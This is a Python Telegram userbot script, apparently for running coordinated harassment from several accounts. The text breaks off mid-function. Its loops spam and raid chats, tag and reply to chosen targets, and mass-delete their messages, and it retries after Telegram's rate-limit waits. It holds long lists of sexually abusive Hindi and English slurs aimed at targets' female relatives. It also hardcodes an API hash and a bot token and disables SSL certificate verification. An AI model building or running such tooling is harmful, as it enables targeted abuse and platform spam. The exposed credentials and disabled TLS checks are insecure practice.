# Script By Dark
# Build By Dark 💠
# Complete Multi-Account Infrastructure Merge & Hoster System
# (With Hybrid Bootloader, Custom MixLoops, & Zero-Latency Async Offloading)

import asyncio
import os
import time
import json
import random
import logging
import traceback
import re
import ssl
import sys
import platform
import zipfile
import glob
import uuid
from contextlib import suppress
from pathlib import Path
from typing import Dict, Set, Optional, List, Tuple
from io import BytesIO

import requests
from gtts import gTTS

# 🔥 UVLOOP INTEGRATION FOR GOD-LEVEL PING 🔥
try:
    import uvloop
    uvloop.install()
    print("⚡ uvloop installed successfully! Running on max speed.")
except ImportError:
    print("⚠️ uvloop not found or unsupported OS. Falling back to default asyncio.")

try:
    import yt_dlp
    YTDLP_AVAILABLE = True
except ImportError:
    YTDLP_AVAILABLE = False

try:
    from transformers import AutoModelForCausalLM, AutoTokenizer
    import torch
    TRANSFORMERS_AVAILABLE = True
except ImportError:
    TRANSFORMERS_AVAILABLE = False

from telethon import TelegramClient, events, functions, types, Button
from telethon.sessions import StringSession
from telethon.tl.types import ChatAdminRights, ChatBannedRights, InputChatUploadedPhoto
from telethon.tl.functions.channels import JoinChannelRequest, InviteToChannelRequest, EditAdminRequest, EditBannedRequest, EditTitleRequest, EditPhotoRequest
from telethon.tl.functions.messages import ImportChatInviteRequest, EditChatDefaultBannedRightsRequest
from telethon.tl.functions.account import UpdateNotifySettingsRequest
from telethon.tl.types import InputPeerNotifySettings
from telethon.errors import FloodWaitError, SessionPasswordNeededError, RPCError, UserNotParticipantError

# ==========================================
# 1. MASTER BOT SETTINGS (HOST BOT)
# ========================================
HOST_API_ID = 34708851
HOST_API_HASH = "ca637c3450161a97797043198618b1ec"
BOT_TOKEN = "9191397688:AAGUw7qk1bL7Ta0VWh0P9NbKVOIRAeFF2mo" 
SUPER_OWNER_ID =8368839767
MUST_JOIN_CHANNEL = "drkdreamp" 
# ────────────────────────────────────────────────
#                         BASIC SET-UP    
# ────────────────────────────────────────────────
ssl._create_default_https_context = ssl._create_unverified_context
BASE_DIR = os.getcwd()

DOWNLOAD_PATH = os.path.join(BASE_DIR, "downloads")
os.makedirs(DOWNLOAD_PATH, exist_ok=True)

TEMP_PATH = os.path.join(BASE_DIR, "temp")
os.makedirs(TEMP_PATH, exist_ok=True)

MEDIA_STORE_PATH = os.path.join(BASE_DIR, "mreply_media")
os.makedirs(MEDIA_STORE_PATH, exist_ok=True)

DB_FILE = os.path.join(BASE_DIR, "users_db.json")
MREPLY_FILE = os.path.join(BASE_DIR, "mreply_data.json")
LOCKS_FILE = os.path.join(BASE_DIR, "bot_locks_data.json")

# Emoji regex covering standard unicode emoji blocks
EMOJI_REGEX = re.compile(
    r"[\U0001F000-\U0001FAFF\U00002700-\U000027BF\U0001F300-\U0001F5FF"
    r"\U0001F600-\U0001F64F\U0001F680-\U0001F6FF\U00002600-\U000026FF]"
)

def _load_pool() -> List[dict]:
    if os.path.exists(MREPLY_FILE):
        try:
            with open(MREPLY_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, list): return data
        except Exception: pass
    return []

def _save_pool(pool: list):
    try:
        with open(MREPLY_FILE, "w", encoding="utf-8") as f:
            json.dump(pool, f, indent=4)
    except Exception: pass

def _load_persisted_locks() -> dict:
    if os.path.exists(LOCKS_FILE):
        try:
            with open(LOCKS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception: pass
    return {}

def _save_persisted_locks(data: dict):
    try:
        with open(LOCKS_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, indent=4)
    except Exception: pass

def save_user_state_data(owner_id: int, mreply_targets: list, dm_locks: dict):
    data = _load_persisted_locks()
    user_bucket = data.setdefault(str(owner_id), {})
    user_bucket["mreply_users"] = mreply_targets
    user_bucket["dm_locks"] = dm_locks
    _save_persisted_locks(data)

# In-memory Database & States
host_bot = TelegramClient("mexo_host", HOST_API_ID, HOST_API_HASH)
user_states = {}       
user_temp_data = {}         
active_clients = {}    
global_tasks = {}

# 🔥 GLOBAL SUPER LOCK FOR STRICT ONE-BY-ONE EXECUTION 🔥
global_super_lock = asyncio.Lock()

def load_db():
    if os.path.exists(DB_FILE):
        with open(DB_FILE, "r") as f:
            return json.load(f)
    return {}

def save_db(data):
    with open(DB_FILE, "w") as f:
        json.dump(data, f, indent=4)

def is_sudo(user_id: int) -> bool:
    if user_id == SUPER_OWNER_ID:
        return True
    db = load_db()
    return user_id in db.get("sudo_users", [])

def register_bot_user(user_id: int):
    db = load_db()
    all_users = db.setdefault("all_users", [])
    if user_id not in all_users:
        all_users.append(user_id)
        save_db(db)

async def is_user_joined_channel(user_id: int) -> bool:
    try:
        ch_name = (MUST_JOIN_CHANNEL or "").lstrip("@").strip()
        if not ch_name:
            return True
        ch_entity = await host_bot.get_entity(ch_name)
        await host_bot(functions.channels.GetParticipantRequest(
            channel=ch_entity,
            participant=user_id
        ))
        return True
    except UserNotParticipantError:
        return False
    except Exception as e:
        print(f"Channel Check Error: {e}")
        return True

# ────────────────────────────────────────────────
#          SAFE EXECUTION ENGINE (FLOOD BYPASS)
# ────────────────────────────────────────────────
async def safe_execute_one_by_one(client, actions, delay=1.5):
    results = []
    for action in actions:
        try:
            res = await action()
            results.append(res)
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 2)
            try:
                res = await action()
                results.append(res)
            except Exception:
                pass
        except RPCError:
            pass
        except Exception:
            pass
        
        await asyncio.sleep(delay)
    return results

# ────────────────────────────────────────────────
#          SMART AUTO-FONT ENGINE
# ────────────────────────────────────────────────
_TC = {'A':'A','B':'B','C':'C','D':'D','E':'E','F':'F','G':'G','H':'H','I':'I','J':'J','K':'K','L':'L','M':'M','N':'N','O':'O','P':'P','Q':'Q','R':'R','S':'S','T':'T','U':'U','V':'V','W':'W','X':'X','Y':'Y','Z':'Z','a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ғ','g':'ɢ','h':'ʜ','i':'ɪ','j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ','s':'s','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'𝙯'}

def tc(t: str) -> str:
    if not isinstance(t, str): return t
    parts = re.split(r'(https?://\S+|@\w+|t\.me/\S+|`[^`]+`)', t)
    res = ""
    for i, part in enumerate(parts):
        if i % 2 == 0: 
            res += "".join(_TC.get(c, c) for c in part)
        else: 
            res += part
    return res

# ────────────────────────────────────────────────
#          ISOLATED STORAGE ARCHITECTURE
# ────────────────────────────────────────────────
class AccountState:
    def __init__(self, session_name: str, owner_id: int):
        self.session_name = session_name
        self.owner_id = owner_id
        self.prefix = "."
        self.admins: Set[int] = set()
        self.notes: Dict[int, str] = {}
        self.menu_banner_msg: Optional[tuple] = None
        self.auto_react_emoji: Optional[str] = None
        self.muted_users: Set[int] = set()
        self.global_muted: Set[int] = set()
        self.reply_users: Set[int] = set()
        self.rr_users: Set[int] = set()
        self.flag_users: Set[int] = set()
        self.hrr_users: Set[int] = set()
        self.replygod_users: Set[int] = set()
        self.airoast_users: Set[int] = set()
        self.replynab_users: Dict[int, Dict[str, object]] = {}
        self.spray_tasks: Dict[int, asyncio.Task] = {}
        self.group_locks: Set[int] = set()
        self.safe_users: Set[int] = set()
        self.auto_delete_chats: Dict[int, bool] = {}
        self.auto_delete_users: Dict[int, Set[int]] = {}
        self.swipe_active: Dict[int, str] = {}
        self.spam_active: Dict[int, str] = {}
        self.mixloop_cfg: Dict[str, List[str]] = {}
        
        # Load Persisted Memory for target arrays
        stored = _load_persisted_locks().get(str(owner_id), {})
        self.mreply_users: Set[int] = set(stored.get("mreply_users", []))
        self.dm_locks: Dict[int, Set[str]] = {
            int(k): set(v) for k, v in stored.get("dm_locks", {}).items()
        }
        
        self.autoblock: bool = False
        self.antispam: Dict[int, bool] = {}
        self.ai_chat_active: Dict[int, bool] = {}
        self.ai_chat_history: Dict[int, List] = {}
        
        self.downloading_music: Dict[int, bool] = {}
        self.slide_targets: Dict[int, Dict[int, bool]] = {}
        self.ghost_mode: bool = False
        self.save_one_time: bool = True
        self.autofont: bool = False
        self.afk_mode: bool = False
        self.afk_reason: str = ""
        self.afk_start: float = 0.0
        self.FASTGC_STATE: Dict[str, Optional[object]] = {"active": False, "template": None, "task": None, "chat_id": None}
        self.delays: Dict[str, float] = {
            "spam": 1.2, "picspam": 1.5, "slide": 1.2, "tagall": 5.0, "raid": 1.2
        }
        self.running_tasks: Dict[str, asyncio.Task] = {}
        
        self.picspam_cfg: Dict[int, Dict] = {}
        self.raid_cfg: Dict[int, Dict] = {}
        self.ghost_cfg: Dict[int, Dict] = {}
        self.selfghost_cfg: Dict[int, Dict] = {}
        self.target_cfg: Dict[int, Dict] = {}
        self.react_cfg: Dict[int, Dict] = {}
        self._last_target: Dict[Tuple[int, int], float] = {}
        self.original_profile: Dict = {}
        self.cloned_photo_ids: List = []

    def get_delay(self, task: str) -> float:
        return self.delays.get(task, 1.2)

    async def start_task(self, name: str, coro) -> None:
        await self.stop_task(name)
        self.running_tasks[name] = asyncio.create_task(coro)

    async def stop_task(self, name: str) -> bool:
        task = self.running_tasks.pop(name, None)
        if not task: return False
        if not task.done():
            task.cancel()
            with suppress(asyncio.CancelledError): await task
        return True

GLOBAL_STATES: Dict[str, AccountState] = {}
commands = {}

# ────────────────────────────────────────────────
#              GLOBAL CONSTANTS & LISTS
# ────────────────────────────────────────────────
START_TIME = time.time()
ANTHROPIC_API_KEY = ""
AI_MODEL = "claude-3-5-haiku-20241022"
USE_LOCAL_AI = True
LOCAL_MODEL_NAME = "gpt2"
SAVAGE_MODE = True
ROAST_INTENSITY = "high"

local_model = None
local_tokenizer = None
if USE_LOCAL_AI and TRANSFORMERS_AVAILABLE:
    with suppress(Exception):
        local_tokenizer = AutoTokenizer.from_pretrained(LOCAL_MODEL_NAME)
        local_model = AutoModelForCausalLM.from_pretrained(LOCAL_MODEL_NAME)
        if local_tokenizer.pad_token is None:
            local_tokenizer.pad_token = local_tokenizer.eos_token

Dark_BOTS = []
GC_FAST_EMOJIS = ["❤️","🧡","💛","💚","💙","💜","🖤","🤍","🤎","🩷","🩵","🩶","💖","💘","💝","💗","💓","💞","💕","💟","❣️","❤️‍🔥","❤️‍🩹"]

slide_messages = [
    "Choti jaati ke pille msg slide mt kr 😂🥀", "Chup joker slide kese derha tu", "Dekh teri maa ke cudne ka tym hogya ⏰️", "Tri Ma Marjaye Ameen 🙏🤣😭😭🤣💔🤣🥀💔","idhr a takle bhag kese rha he", "Chl chl tmkc me aag laga du 😂🔥","Ny ny try maa rndi bat khtm 🗽", "Oy teri maa puri banner jaati se chude 😂🔥","Oy haste haste tri maa chudjaye 😂😂😂", "Oy tri maa ke bhosde me statue of liberty 🗽", "Chup rndyk jaake apne baap ke sth naali saf krwa 🤢🤢🤢","Teri maa ke marne ke bad tere baap ko bhi uske sath dafan krwa dunga!",    "🔺पिल्लै Tᴜᴊʜᴇ ᴍᴀʀᴇɴɢᴇ ʏᴀʜɪ ᴅᴇʟʜɪ ᴍᴀʏᴜʀ ᴠɪʜᴀʀ ᴍᴇ ᴊᴀʙ ᴍᴀʀᴇɴɢᴇ ᴅᴇᴋʜ ʟᴇɴᴀ 🔥>💀",
    "😖ᴛᴇʀᴀ ᴅᴀᴅᴀ ᴬᴺᴳᴿᴱᶻᴼ ᴋᴀ ɴᴏᴋᴀʀ👞",
    "Aaj ki Raat Teri maa k Sath 🫡💔🫡💔🫡💔🫡💔🍒☝🏻☝🏻🤲🏻☝🏻",
    " chup ᴛᴇʀɪ ᴍᴀ ʀᴀɴᴅi🤪᭄",
    "Hindi me cudega??\nSunn fir शेर भी तु , bndar भी तु ,\nलण्ड मेरा चुस के पीता भी तु..",
    "Sorry sir no मां चुदाई allowed ✋🏿🚫",
    "dhek teri maa chodne ke taynat hai 🫡🫡🫡🫡🫡🫡🫡",
    "𝘾𝙃𝙐𝙋 𝙏ᴇʀɪ 𝙈𝘼 𝙍𝘼NDI👻",
    "*, ☞︎︎︎. 𝘾𝙃𝘼𝙇 ☮️ 𝙏ᴇʀI 🤞🏻 𝙈𝘼𝘼 🙈 𝙍𝘼NDI ❤",
    "DᴇᴋH mai tere ko ᧁꪖꪶﺃ dunga tu\nMere ko ek काम 𝙠𝙧𝙩𝙚 dono milke आपकी ma chodte h 💙❤️🩵💜🩶🤎🤍🩷"
]

DEFAULT_RAID_TEXTS = [
    " ᴄʜᴜᴅɴᴇ ᴋᴀ ᴛɪᴍᴇ ʜᴏɢʏᴀ ᴛᴇʀᴀ {name} ", " {name} ᑕᕼᑌᑭ 尺卂几ᗪ|Ҝ乇", " ᴀᴀᴊᴀ ʟᴜɴᴅ ᴄʜᴜs ʟᴇ",
    " {name} 𝑻𝒆𝒓𝒊 𝑴𝒂𝒂 𝒌𝒂 𝒃𝒉𝒐𝒔𝒅𝒂 ", " {name} Bʜᴀɢ ʀɴʏᴅᴋᴇ", " {name} Tᴇʀɪ Mᴏᴍ Cʜᴜᴅ Gʏɪ Bʟᴀʜʜ Bʟᴀʜʜ ",
    " Rɪᴘ Mᴀᴅʜᴀʀᴄʜᴏᴅ {name} 💣", " {name} ƬЄƦƖ Ɱƛƛ Ƙƛ ƁӇƧƊƛ ‼️",
    " < Ƭᴇʀɪ Mom Ʀᴀꪀᴅɪ > 【🍻】 {name} ", " {name} Lᴜɴᴅ Pᴇ Uᴄʜᴀʟ Pɪʟʟᴇ",
    " {name} Mᴀᴀ Rᴀɴᴅɪ Tᴇʀɪ Mᴜᴊᴇ Kʏᴀ ", " {name} Aᴀɢ Lᴀɢ Gʏɪ Tᴇʀɪ Bᴜᴀ Kᴇ Bʜᴏsᴅᴇ Mᴇʜ ",
    " {name} Tʀɪ Mᴏᴍ Kɪ Bʀᴀ Cʜᴜʀᴀ Lɪ Mᴇɴᴇ", " {name} Tᴇʀɪ Bʜᴇɴ Kᴇ Bʜᴏsᴅᴇ Pᴇ Cʜᴀᴋᴜ Mᴀʀᴜ","🐍 {name} OHH RANDYKE BACHE CHUDVALI TERI MAA",
    "{name} DᴜR KʜAᴅɪ Hᴏ PᴀSs Tᴏ AᴀO😄😄LᴀN KʜAᴅA HᴀI MᴜH Mᴇ Tᴏʜ Lᴏ💢💢",
    "{name} Tᴇʀɪ Bʜᴇɴ Kᴇ Bʜᴏsᴅᴇ Pᴀʀ Lᴀᴀᴛ Mᴀʀᴜɴɢᴀ",
    " {name} Tᴇʀɪ Bᴜᴀ Rᴀɴᴅɪ",
    " {name} Tᴇʀɪ Mᴀᴀ Cʜᴏᴅɴᴇ Nɪᴄᴋ Iɴᴅɪᴀɴs Aʏᴇ ʜ",
    "{name} तू बात बात पर अपनी मां क्यों चूदवाता ह 🤔🤔",
    " {name} Tᴇʀɪ Mᴀᴀ Rᴀɴᴅɪ",
    " {name} 𝙊 𝙋𝙊𝙇𝙎 𝘼𝙂𝘼𝙔𝙄 𝙋𝙊𝙇𝙎  TERI 𝙈𝘼 𝘾𝙃𝙊𝘿𝙉𝙀 𝙋𝙊𝙇𝙎 𝘼𝙂𝘼𝙔𝙄 𝙋𝙊𝙇𝙎 👮🏻‍♂️🚔‼️🗿🏃🏻",
    " {name} Mᴀᴀ ᴄʜᴜᴅᴡᴀ ᴀᴘɴɪ",
    " {name} Mᴀᴅᴀʀᴄʜᴏᴅ  Kᴇ Lᴀʀᴄᴇ ",
    " {name} Tᴜ Tᴏʜ Mᴇʀɪ Jʜᴀᴀᴛ Kᴀ Bᴀᴀʟ Hᴀ",
    " {name} Tᴇʀɪ Mᴀᴀ Cʜᴜᴅᴋᴇ Mᴀʀ Q Nʜɪ Jᴀᴀᴛɪ",
    " {name} Tᴇʀɪ Mᴀᴀ Cʜᴏᴅ ᴅɪ ᴍᴇɴᴇ",
    " {name} Sʜᴜᴛᴜᴘ  Rɴᴅʏᴄᴇ",
    " {name} Kʏᴀ Kʜᴇʀᴀ Rɴᴅʏᴄʀ Bᴀᴄʜʜᴇ",
    " {name} Tᴇʀɪ Bᴜᴀ Dɪɴᴏ Kᴀ Lᴜɴᴅ Lᴇᴛɪ ʜ ",
    " {name} पंखा chalu kar तेरी maa ne पाद मारी ",
    " {name} Cʜᴀʟ Rɴᴅʏᴄᴇ Bᴀᴄᴄʜᴇ",
]

CUSTOM_SPAM_TEXTS = [
    r"""____{target}   HAND SPAMMERS TUMHHARII MAA KO CHOD KE MARDU 😍💕//////////////////////////////////////////////

""" * 4,
    r"""{target}  𝘊𝘏𝘈𝘈𝘙   𝘊𝘏𝘈𝘞𝘈𝘕𝘐       𝘎𝘏𝘖𝘋    𝘗𝘌    𝘛𝘜    𝘚𝘈𝘉𝘒𝘐    𝘔𝘈𝘈     𝘔𝘌𝘙𝘌    𝘓𝘖𝘋𝘌    𝘗𝘌ꦾꦹ🎋 «《🍃🩶》»
┃   ┃    ┃   ┃   ┃   ┃  ┃   ┃  ┃   ┃ 
  ══━━━━﹝🌀🌪️﹞━━━━══

""" * 4,
    r"""<{target}> TᴇʀI MᴀA Kɪ CʜᴜT Pᴇ MᴜᴋᴋE MᴀʀᴜɴɢA !🧡>







<{target}L> TᴇʀI MᴀA Kɪ CʜᴜT Pᴇ MᴜᴋᴋE MᴀʀᴜɴɢA !🧡>

""" * 4
]


reply_list = ["teri maa ke bur meh anda re","marunga teri maa ko pakd ke","le re lund ke maa chuda tu","beta teri bhen ki bur pe chakku marunga","marunga 100 ginonga ek","apni maa ke bosde meh ja tu","ek 2 teen teri maa sabki queen","hamse larega toh lore pe bajayega 😍😍","haste haste teri maa chodu","teri bhen ki bur beta"]
reply_texts = ["sun teri maa e-randi","maa chuda tu","hell nah your mom is whore","are rndyke lame pille","2 thapad meh teri maa chud jayegi","boring e-fyter teri maa randi","meh kahda teri maa ke chucho par","beta teri maa toh merse chudegi","areh mera loda kyu chus rha h tu"]
fun_texts = ["teri maa ke nudes telegram pe leak kyu hoe","meh toh sirf teri maa chodunga","lund pe baith mere","speed bada pille kitna slow h ","aree chutiye maa chuda na tu","teri maa bhangi swipe kese de rha tu","teri maa randi h toh ham kya kre","ham sab tumri mom ek ek krke chodnge","tu tu bs hamre lun pe jhulega"]
flag_texts = ["γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇮🇳 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇯🇵 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇺🇸  ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂  🇬🇧 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇰🇷  ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇩🇪 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂  🇫🇷 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇮🇹 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇧🇷 ", "γου𝙧 мοм ιѕ ωнοяє мγ ϲнιℓ∂ 🇨🇦 "]
heart_replies =  ["कमजोर रण्डी तेरी मां 🩶᭪","कमजोर रण्डी तेरी मां 🩵᭪","कमजोर रण्डी तेरी मां 🩷᭪","कमजोर रण्डी तेरी मां  🤍᭪","कमजोर रण्डी तेरी मां 🤎᭪","कमजोर रण्डी तेरी मां  🖤᭪","कमजोर रण्डी तेरी मां 💜᭪","कमजोर रण्डी तेरी मां 💙᭪","कमजोर रण्डी तेरी मां  💛᭪","कमजोर रण्डी तेरी मां  🧡᭪","कमजोर रण्डी तेरी मां ❤️᭪","कमजोर रण्डी तेरी मां 💚᭪","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🩶₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🩵₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🩷₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🤍₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🖤₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛🤎₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛💜₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛💙₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛💚₊⊹","𝙈𝘼𝘼 𝙍𝘼نڈ𝙄 𝙏𝙀𝙍𝙄: ̗̀➛💛₊⊹"]

def register_cmd(names, needs_reply: bool = False, group_only: bool = False):
    def decorator(func):
        name_list = [names] if isinstance(names, str) else names
        for name in name_list:
            key = (name or "").lower().strip()
            commands[key] = {"func": func, "needs_reply": needs_reply, "group_only": group_only}
        return func
    return decorator

async def safe_edit(event, text: str, use_font: bool = True):
    if not text: return
    
    if use_font:
        text = tc(text)
    
    safe_cmds = ["ping", "status", "alive", "nio", "latency","menu1","menu2","menu3","menu4","menu5","menu6","menu7","menu8","menu9","menu10","menu11","menu12", "menu13", "info", "help", "menu", "flex"]
    
    raw_text = getattr(event, "raw_text", "").lower()
    cmd_word = ""
    if raw_text:
        parts = raw_text.split()
        if parts and len(parts[0]) > 1:
            cmd_word = parts[0][1:] 
            
    is_safe_cmd = cmd_word in safe_cmds
    
    if not is_safe_cmd:
        with suppress(Exception):
            await event.delete()
            
    bot_msg = None
    if not is_safe_cmd:
        try: 
            bot_msg = await event.client.send_message(event.chat_id, text)
        except Exception:
            pass
    else:
        try: bot_msg = await event.edit(text)
        except Exception:
            try: bot_msg = await event.reply(text)
            except: pass

    if bot_msg and not is_safe_cmd:
        async def delete_later(m):
            await asyncio.sleep(5.0) 
            with suppress(Exception):
                await m.delete()
        asyncio.create_task(delete_later(bot_msg))
        
    return bot_msg

async def get_targets(event, arg: str = "") -> Set[int]:
    targets: Set[int] = set()
    if event.is_reply:
        reply = await event.get_reply_message()
        if reply and reply.sender_id: targets.add(int(reply.sender_id))
    if arg:
        for part in arg.strip().split():
            if not part: continue
            if part.isdigit():
                with suppress(Exception): targets.add(int(part))
                continue
            with suppress(Exception):
                ent = await event.client.get_entity(part)
                if ent and getattr(ent, "id", None): targets.add(int(ent.id))
    with suppress(Exception):
        me = await event.client.get_me()
        targets.discard(me.id)
    return targets

async def resolve_user(event, arg: str = "") -> Optional[Tuple[int, str]]:
    if event.is_reply:
        reply = await event.get_reply_message()
        if reply and reply.sender_id:
            user = await event.client.get_entity(reply.sender_id)
            return (user.id, user.first_name or "User")
    if arg:
        parts = arg.strip().split()
        if parts:
            target = parts[0]
            if target.isdigit():
                with suppress(Exception):
                    user = await event.client.get_entity(int(target))
                    return (user.id, user.first_name or "User")
            with suppress(Exception):
                user = await event.client.get_entity(target)
                return (user.id, user.first_name or "User")
    return None

async def do_react(client, chat_id, msg_id, emoji):
    with suppress(Exception):
        await client(functions.messages.SendReactionRequest(
            peer=chat_id, msg_id=msg_id, reaction=[types.ReactionEmoji(emoticon=emoji)]
        ))

def get_savage_response(message: str) -> str:
    pool = {
        "mild": ["That's... a choice 😅", "Not your best moment."],
        "medium": ["Did you really just say that? 💀", "Your brain on airplane mode?"],
        "high": ["Bro think he's smart 😭💀", "Delete this immediately.", "Go touch grass, seriously."],
    }
    return random.choice(pool.get(ROAST_INTENSITY, pool["mild"]))

async def get_ai_response(message: str, chat_id: int, state: AccountState) -> str:
    if USE_LOCAL_AI and local_model and local_tokenizer:
        try:
            state.ai_chat_history.setdefault(chat_id, []).append(message)
            ctx = state.ai_chat_history[chat_id][-5:]
            prompt = "\n".join(ctx) + "\n"
            inputs = local_tokenizer.encode(prompt, return_tensors="pt")
            outputs = local_model.generate(
                inputs, max_length=inputs.shape[1]+50,
                num_return_sequences=1, temperature=0.8,
                do_sample=True, pad_token_id=local_tokenizer.eos_token_id
            )
            resp = local_tokenizer.decode(outputs[0], skip_special_tokens=True)[len(prompt):].strip()
            state.ai_chat_history[chat_id].append(resp)
            return resp if resp else "Hmm... 🤖"
        except Exception:
            return "Server overloaded right now. 🤖"
    return "🤖 AI Engine Offline (Install transformers package)"

def get_raid_texts(state: AccountState, cid: int) -> List[str]:
    cfg = state.raid_cfg.get(cid)
    if cfg and cfg.get("texts"): return cfg["texts"]
    return list(DEFAULT_RAID_TEXTS)

# ────────────────────────────────────────────────
#               BACKGROUND LOOP ENGINES
# ────────────────────────────────────────────────
async def spam_loop(client, cid: int, text: str, state: AccountState):
    while True:
        try:
            await client.send_message(cid, text)
            await asyncio.sleep(state.get_delay("spam"))
        except asyncio.CancelledError: break
        except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
        except Exception: break

async def fspam_loop(client, target_cid: int, from_cid: int, msg_id: int, max_count: int, state: AccountState):
    sent = 0
    while True:
        if max_count > 0 and sent >= max_count:
            break
        try:
            await client.forward_messages(target_cid, msg_id, from_cid)
            sent += 1
            await asyncio.sleep(state.get_delay("spam"))
        except asyncio.CancelledError:
            break
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception:
            break

async def mixloop_task(client, cid: int, target_id: int, target_name: str, reply_to_id: int, preset_name: str, state: AccountState):
    mention = f"[{target_name}](tg://user?id={target_id})"
    while True:
        texts = state.mixloop_cfg.get(preset_name, [])
        if not texts:
            break
        for text in texts:
            try:
                filled = text.replace("{target}", mention)
                await client.send_message(cid, filled, reply_to=reply_to_id if reply_to_id else None, parse_mode='md')
                await asyncio.sleep(state.get_delay("spam"))
            except asyncio.CancelledError: return
            except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
            except Exception: return

async def picspam_loop(client, cid: int, file_id, caption: str, state: AccountState):
    while True:
        try:
            await client.send_file(cid, file_id, caption=caption if caption else None)
            await asyncio.sleep(state.get_delay("picspam"))
        except asyncio.CancelledError: break
        except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
        except Exception: break

async def slide_loop(client, cid: int, rid: int, text: str, state: AccountState):
    while True:
        try:
            await client.send_message(cid, text, reply_to=rid)
            await asyncio.sleep(state.get_delay("slide"))
        except asyncio.CancelledError: break
        except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
        except Exception: break

async def emoloop_task(client, cid: int, rid: int, text: str, state: AccountState):
    emojis = ["🔥", "💀", "😈", "⚡️", "💥", "💣", "🩸", "☠️", "🤡", "😂", "😭", "💔", "🤢", "🤮", "👺", "👽", "👾", "💩", "🐒", "🐕", "🐖", "👎", "🤌", "🤏"]
    while True:
        try:
            msg = f"{text} {random.choice(emojis)}"
            await client.send_message(cid, msg, reply_to=rid)
            await asyncio.sleep(state.get_delay("slide"))
        except asyncio.CancelledError: return
        except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
        except Exception: return

async def tagall_loop(client, cid: int, text: str, state: AccountState):
    while True:
        try:
            mentions = []
            async for u in client.iter_participants(cid, limit=40):
                if not u.bot:
                    mentions.append(f"[{u.first_name or u.id}](tg://user?id={u.id})")
                if len(mentions) >= 8: break
            if mentions:
                await client.send_message(cid, " ".join(mentions) + f"\n{text}")
            await asyncio.sleep(state.get_delay("tagall"))
        except asyncio.CancelledError: break
        except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
        except Exception: break

async def raid_loop(client, cid: int, target_id: int, target_name: str, reply_to_id: int, state: AccountState):
    mention = f"[{target_name}](tg://user?id={target_id})"
    while True:
        texts = get_raid_texts(state, cid)
        for text in texts:
            try:
                filled = text.replace("{name}", mention)
                await client.send_message(cid, filled, reply_to=reply_to_id if reply_to_id else None, parse_mode='md')
                await asyncio.sleep(state.get_delay("raid"))
            except asyncio.CancelledError: return
            except FloodWaitError as fw: await asyncio.sleep(fw.seconds + 1)
            except Exception: return

async def ghost_loop(client, chat_id, state: AccountState):
    while True:
        try:
            cfg = state.ghost_cfg.setdefault(chat_id, {"targets": [], "window_seconds": 300})
            targets = list(cfg.get("targets", []))
            if not targets: break
            window = float(cfg.get("window_seconds", 300))
            now = time.time()
            to_del = []
            async for msg in client.iter_messages(chat_id, limit=200):
                if not msg.sender_id or msg.sender_id not in targets: continue
                ts = msg.date.timestamp() if msg.date else now
                if (now - ts) > window: to_del.append(msg.id)
                if len(to_del) >= 50: break
            if to_del:
                await client.delete_messages(chat_id, to_del)
            await asyncio.sleep(10)
        except asyncio.CancelledError: break
        except Exception: await asyncio.sleep(10)

async def gc_fast_loop(client, chat_id, state: AccountState):
    while state.FASTGC_STATE.get("active"):
        template = state.FASTGC_STATE.get("template")
        if not template: break
        emoji = random.choice(GC_FAST_EMOJIS)
        try:
            new_title = template.replace("{emoji}", emoji)[:128]
            await client(functions.channels.EditTitleRequest(channel=chat_id, title=new_title))
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception: pass
        await asyncio.sleep(1.5)

async def gcname_loop(client, chat_id: int, base_text: str, state: AccountState):
    emojis = ["🔥", "💀", "😈", "⚡️", "💥", "💣", "🩸", "☠️", "☢️", "☣️"]
    while True:
        try:
            new_title = f"{base_text} {random.choice(emojis)}"
            await client(EditTitleRequest(channel=chat_id, title=new_title[:128]))
            await asyncio.sleep(2.0) 
        except asyncio.CancelledError:
            break
        except FloodWaitError as fw:
            await asyncio.sleep(fw.seconds + 1)
        except Exception:
